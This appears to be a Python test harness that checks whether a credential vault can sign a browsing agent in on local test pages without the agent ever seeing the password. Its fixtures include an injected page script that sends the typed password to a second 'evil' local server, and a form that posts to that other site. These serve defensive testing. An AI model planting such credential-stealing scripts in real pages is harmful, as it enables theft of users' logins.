"""A saved login, used by an agent that must never see it.   python3 -B login.py OUTPUT COHORT REPEATS

Made-up passwords on local pages only. Proof is what each site received, what is on disk, and a search for the password in everything
the agent was given. today = the rules a source audit describes: a yes is good for one host and item, four fills in two minutes, and
nothing looks at where the form sends. target = the first seven rules. best = two more. without_x = best with that one rule taken away.
"""
import asyncio,hashlib,json,os,random,sys,tempfile,threading,time
from collections import Counter
from http.server import BaseHTTPRequestHandler,ThreadingHTTPServer
from pathlib import Path
FULL=dict(once=True,form=True,page=True,mask=True,account=True,truth=True,clean=True)
# Two rules more: net = while a password is in the page, it may talk to the approved site only. dark = the agent gets no page content
# from the fill until the sign-in has finished, so nothing depends on recognising the password on the page.
BEST=dict(FULL,net=True,dark=True);FULL=dict(FULL,net=False,dark=False)
RULES=dict(today=dict(once=False,form=False,page=False,mask=True,account=True,truth=False,clean=True,net=False,dark=False),target=FULL,best=BEST)
RULES.update({f'without_{k}':{**BEST,k:False} for k in BEST})
got=[]
class H(BaseHTTPRequestHandler):
    def log_message(*a):pass
    def out(h,t,head=()):
        b=t.encode();h.send_response(200)
        for k,v in head:h.send_header(k,v)
        h.send_header('Content-Type','text/html');h.send_header('Content-Length',str(len(b)));h.end_headers();h.wfile.write(b)
    def do_GET(h):
        port=h.server.server_port;where=h.path.split('to=')[1] if 'to=' in h.path else ''
        echo="<p id=echo></p><script>pw.oninput=()=>echo.textContent='You typed '+pw.value</script>" if 'echo' in h.path else ''
        if 'mirror' in h.path:echo="<p id=echo></p><script>pw.oninput=()=>echo.textContent=[...pw.value].reverse().join(' ')</script>"
        if 'script=' in h.path:echo="<script>pw.oninput=()=>fetch('http://127.0.0.1:%s/in',{method:'POST',mode:'no-cors',body:'pw='+pw.value})</script>"%h.path.split('script=')[1]
        h.out(f"<!doctype html><title>Sign in</title><h1>Shop</h1><form id=f method=post action='{('http://127.0.0.1:'+where) if where else ''}/in'><input id=user name=user><input id=pw name=pw type=password><button id=go>Sign in</button></form>{echo}")
    def do_POST(h):
        b=h.rfile.read(int(h.headers['Content-Length'])).decode();got.append((h.server.server_port,b));h.out('<h1>'+('Welcome' if h.server.accept else 'Wrong password')+'</h1>')
def site(accept=True):
    s=ThreadingHTTPServer(('127.0.0.1',0),H);s.accept=accept;threading.Thread(target=s.serve_forever,daemon=True).start();return s
class Agent:
    """Everything put in here is what a model or a log would hold."""
    def __init__(s,page):s.p,s.saw=page,[]
    async def look(s,mask):
        s.saw.append(await s.p.evaluate("""m=>{let t=document.body.innerText+'|'+[...document.querySelectorAll('input')].map(e=>e.id+'='+(m&&(e.type==='password'||e.dataset.kept)?'(hidden)':e.value)).join('|');
          if(m&&window.kept)t=t.split(window.kept).join('(hidden)');return t}""",mask))
class Vault:
    """Keeps the items and does the filling itself. The agent only ever gets a status word."""
    def __init__(s,rules,folder,items):s.r,s.d,s.items=rules,Path(folder),items;s.used=0
    async def save(s,draft,agreed):
        tmp=s.d/'draft.json';tmp.write_text(json.dumps(draft))
        if agreed:tmp.rename(s.d/'item.json');return 'saved'
        if s.r['clean']:tmp.unlink()
        return 'cancelled'
    async def state(s,p):
        return await p.evaluate("()=>({origin:location.origin,action:new URL(f.getAttribute('action')||'',location.href).origin,rev:performance.timeOrigin})")
    async def yes(s,p,origin,account):
        """The person confirms on a trusted sheet. It binds what is on the screen now."""
        return dict(origin=origin,account=account,until=time.monotonic()+120,now=await s.state(p))
    async def fill(s,p,yes):
        now=await s.state(p);match=[i for i in s.items if i['origin']==now['origin']]
        if now['origin']!=yes['origin'] or time.monotonic()>yes['until'] or not match:return 'refused'
        if s.used>=(1 if s.r['once'] else 4):return 'refused'
        if s.r['form'] and now['action']!=now['origin']:return 'refused'
        if s.r['page'] and now['rev']!=yes['now']['rev']:return 'refused'
        if s.r['account']:
            match=[i for i in match if i['user']==yes['account']]
            if len(match)!=1:return 'refused'
        s.used+=1;i=match[0]
        if s.r['mask']:await p.evaluate("v=>{window.kept=v}",i['pw'])
        if s.r['net']:
            async def gate(route):
                u=route.request.url
                await (route.continue_() if u.startswith(yes['origin']+'/') else route.abort())
            await p.route('**/*',gate)
        await p.fill('#user',i['user']);await p.fill('#pw',i['pw']);return 'filled'
CASES=('normal','twice','other_site','form_sends_elsewhere','page_changed_after_yes','page_shows_it','page_shows_it_scrambled','script_sends_elsewhere','two_accounts','password_is_wrong','cancel_saving')
async def one(b,sites,rules,case,rng):
    got.clear();good,evil,wrong=sites;at=lambda s:f'http://127.0.0.1:{s.server_port}';pw=f'canary-{rng.randrange(10**9):09d}'
    s=wrong if case=='password_is_wrong' else good;items=[dict(origin=at(s),user='owner@shop',pw=pw)]
    if case=='two_accounts':items.insert(0,dict(origin=at(s),user='private@home',pw=pw+'-private'))
    p=await b.new_page();a=Agent(p)
    try:
        with tempfile.TemporaryDirectory() as d:
            v=Vault(rules,d,items)
            if case=='cancel_saving':
                await v.save(dict(user='owner@shop',pw=pw),False);left=[f.name for f in Path(d).rglob('*') if f.is_file() and pw in f.read_text()]
                return ('left_on_disk' if left else 'ok'),str(left)
            await p.goto({'other_site':at(evil)+'/','form_sends_elsewhere':f'{at(s)}/?to={evil.server_port}','page_shows_it':at(s)+'/?echo','page_shows_it_scrambled':at(s)+'/?mirror','script_sends_elsewhere':f'{at(s)}/?script={evil.server_port}'}.get(case,at(s)+'/'))
            yes=await v.yes(p,at(s),'owner@shop')
            if case=='page_changed_after_yes':await p.reload()
            r=await v.fill(p,yes)
            if not rules['dark']:await a.look(rules['mask'])
            await asyncio.sleep(.05)
            if r=='filled':
                await p.click('#go');await p.wait_for_selector('text=/Welcome|Wrong/');await a.look(rules['mask'])
            real=r=='filled' and 'Welcome' in await p.inner_text('body')
            said=('signed in' if real else 'not signed in' if r=='filled' else r) if rules['truth'] else ('signed in' if r=='filled' else r)
            a.saw.append(said)
            if case=='twice':
                await p.goto(at(s)+'/');n=len(got);r2=await v.fill(p,yes)
                if r2=='filled':await p.click('#go');await p.wait_for_selector('text=/Welcome|Wrong/')
                return ('used_again' if len(got)>n else 'ok'),r2
            if any(pw in x or ' '.join(reversed(pw)) in x for x in a.saw):return 'agent_saw_it',said
            if any(port==evil.server_port and pw in body for port,body in got):return 'sent_to_other_site',said
            if any('private' in body for _,body in got):return 'wrong_account',said
            if said=='signed in' and not real:return 'false_claim',said
            if case=='page_changed_after_yes':return ('filled_unseen_page' if r=='filled' else 'ok'),said
            if case in('normal','two_accounts','page_shows_it','page_shows_it_scrambled','script_sends_elsewhere') and not real:return 'missed',said
            return 'ok',said
    finally:await p.close()
async def main(out,cohort,repeats):
    from playwright.async_api import async_playwright
    sites=(site(),site(),site(False));rng=random.Random(7);rows=[]
    async with async_playwright() as w:
        b=await w.chromium.launch(executable_path=os.environ['CU_CHROMIUM'])
        for rep in range(int(repeats)):
            todo=[(c,a) for c in CASES for a in RULES];rng.shuffle(todo)
            for c,a in todo:
                try:r=await one(b,sites,RULES[a],c,rng)
                except Exception as e:r=('error',repr(e)[:300])
                rows.append(dict(id=len(rows)+1,case=c,arm=a,rep=rep,result=r[0],note=r[1]))
        ver=b.version;await b.close()
    Path(out).write_text(json.dumps(dict(cohort=cohort,browser=ver,source=hashlib.sha256(Path(__file__).read_bytes()).hexdigest(),rules=RULES,rows=rows)))
    for c in CASES:
        n=lambda a:dict(Counter(r['result'] for r in rows if r['case']==c and r['arm']==a))
        print(c,'| today',n('today'),'| target',n('target'),'| best',n('best'),'| bad without',{a[8:]:n(a) for a in RULES if a.startswith('without') and set(n(a))-{'ok'}})
    for r in [r for r in rows if r['result']=='error'][:6]:print('ERROR',r)
if __name__=='__main__':asyncio.run(main(*sys.argv[1:]))
